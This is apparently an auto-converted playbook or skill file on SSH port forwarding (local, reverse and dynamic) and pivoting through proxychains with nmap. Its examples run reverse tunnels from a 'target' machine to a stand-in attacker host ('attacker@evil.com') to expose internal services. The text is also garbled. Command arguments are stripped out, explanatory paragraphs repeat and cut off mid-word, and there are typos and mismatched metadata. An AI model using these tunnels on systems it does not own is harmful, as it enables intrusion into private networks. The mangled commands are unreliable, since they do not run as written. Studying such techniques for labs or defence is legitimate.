---
id: challenge-port-forwarding-with-ssh-014e32
name: port forwarding with ssh
description: We can forward a port on the local machine to a port on the remote machine by adding the flag "-L" with SSH. Also, it is required the remote SSH username/password.
category: pwn
triggers: [port forwarding with ssh, general, unknown, port, forwarding, ssh]
tools: [nmap, file, john]
artifacts: [.conf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-bc7936d84ed9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# port forwarding with ssh

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-bc7936d84ed9.json` (`TECH-0D72C53F465471E1`)
**Source validation:** `imported`

## When to use

- port forwarding with ssh
- general
- Unknown

## Steps

### 1. Local Port Forwarding

We can forward a port on the local machine to a port on the remote machine by adding the flag "-L" with SSH. Also, it is required the remote SSH username/password.

```bash
ssh -L [:].: remote-user@

# -f: Background
# -N Do not execute remote commands
ssh -L [:]:: remote-user@ -fN
```

### 2. Stop Local Port Forwarding

To stop the local port forwarding if it is running background, find the process ID and specify it to kill command.

```bash
ps aux | grep ssh
kill
```

### 3. Remote Port Forwarding (Reverse Port Forwarding)

We can forward a port on the remote machine to a port on the local machine by adding the flag "-R" with SSH.

```bash
ssh -R [:]:: remote-user@
```

### 4. Examples

Run the following command on remote (target) machine:

```bash
# Example 1
ssh -R 8080:127.0.0.1:3000 attacker@evil.com
# Now access to 127.0.0.1:3000 in local machine. That means taht we can access to 127.0.0.1:8080 of remote machine.

# Example 2
ssh -R {target_ip}:5555:127.0.0.1:4444 attacker@evil.com
# Now access to 127.0.0.1:4444 in local machine. That means that we can access to the remote's internal service ({target_ip}:5555).
```

### 5. Dynamic Port Forwarding

If we cannot determine the remote ports opened internally, we can find them using dynamic port forwarding. First off, execute the dynamic port forwarding using ssh. And update the configuration for Proxychains. In “/etc/proxychains.conf”, comment out “socks4 127.0.0.1 9050" and add “socks5 127.0.0.1 1337” on the bottom of the file. After that, try port scanning to find open ports of the remote machine over 127.0.0.1. When we found the open ports, we can execute the Local Port Forwarding using th

```bash
ssh -D 1337 remote-user@
```

### 6. Dynamic Port Forwarding (command 2)

If we cannot determine the remote ports opened internally, we can find them using dynamic port forwarding. First off, execute the dynamic port forwarding using ssh. And update the configuration for Proxychains. In “/etc/proxychains.conf”, comment out “socks4 127.0.0.1 9050" and add “socks5 127.0.0.1 1337” on the bottom of the file. After that, try port scanning to find open ports of the remote machine over 127.0.0.1. When we found the open ports, we can execute the Local Port Forwarding using th

```bash
# socks4 127.0.0.1 9050
socks5 127.0.0.1 1337
```

### 7. Dynamic Port Forwarding (command 3)

If we cannot determine the remote ports opened internally, we can find them using dynamic port forwarding. First off, execute the dynamic port forwarding using ssh. And update the configuration for Proxychains. In “/etc/proxychains.conf”, comment out “socks4 127.0.0.1 9050" and add “socks5 127.0.0.1 1337” on the bottom of the file. After that, try port scanning to find open ports of the remote machine over 127.0.0.1. When we found the open ports, we can execute the Local Port Forwarding using th

```bash
proxychains nmap 127.0.0.1
```

### 8. 1. Generate SSH Keys in Remote Machine

Then save them (public key and private key) to arbitrary folder. Copy the content of public key (id_rsa.pug).

```bash
ssh-keygen
```

### 9. 1. Generate SSH Keys in Remote Machine (command 2)

Then save them (public key and private key) to arbitrary folder. Copy the content of public key (id_rsa.pug).

```bash
mkdir /home/remote-user/reverse-keys
mv id_rsa /home/remote-user/reverse-keys
mv id_rsa.pub /home/remote-user/reverse-keys
```

### 10. 2. Add Content of Public Key to authorized_key in Your Local Machine

To clarify that the key only for reverse connection, add the following line to this content in authorized_key. Check if SSH server is running. If the server is not running, start SSH server.

```bash
echo 'content of publick key' >> ~/.ssh/authorized_key
```

### 11. 2. Add Content of Public Key to authorized_key in Your Local Machine (command 2)

To clarify that the key only for reverse connection, add the following line to this content in authorized_key. Check if SSH server is running. If the server is not running, start SSH server.

```bash
# ~/.ssh/authorized_key
command="echo 'This account can only be used for port forwarding'",no-agent-forwarding,no-x11-forwarding,no-pty id-rsa
AAAAAB3NzaC........
```

### 12. 2. Add Content of Public Key to authorized_key in Your Local Machine (command 3)

To clarify that the key only for reverse connection, add the following line to this content in authorized_key. Check if SSH server is running. If the server is not running, start SSH server.

```bash
sudo systemctl status ssh
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
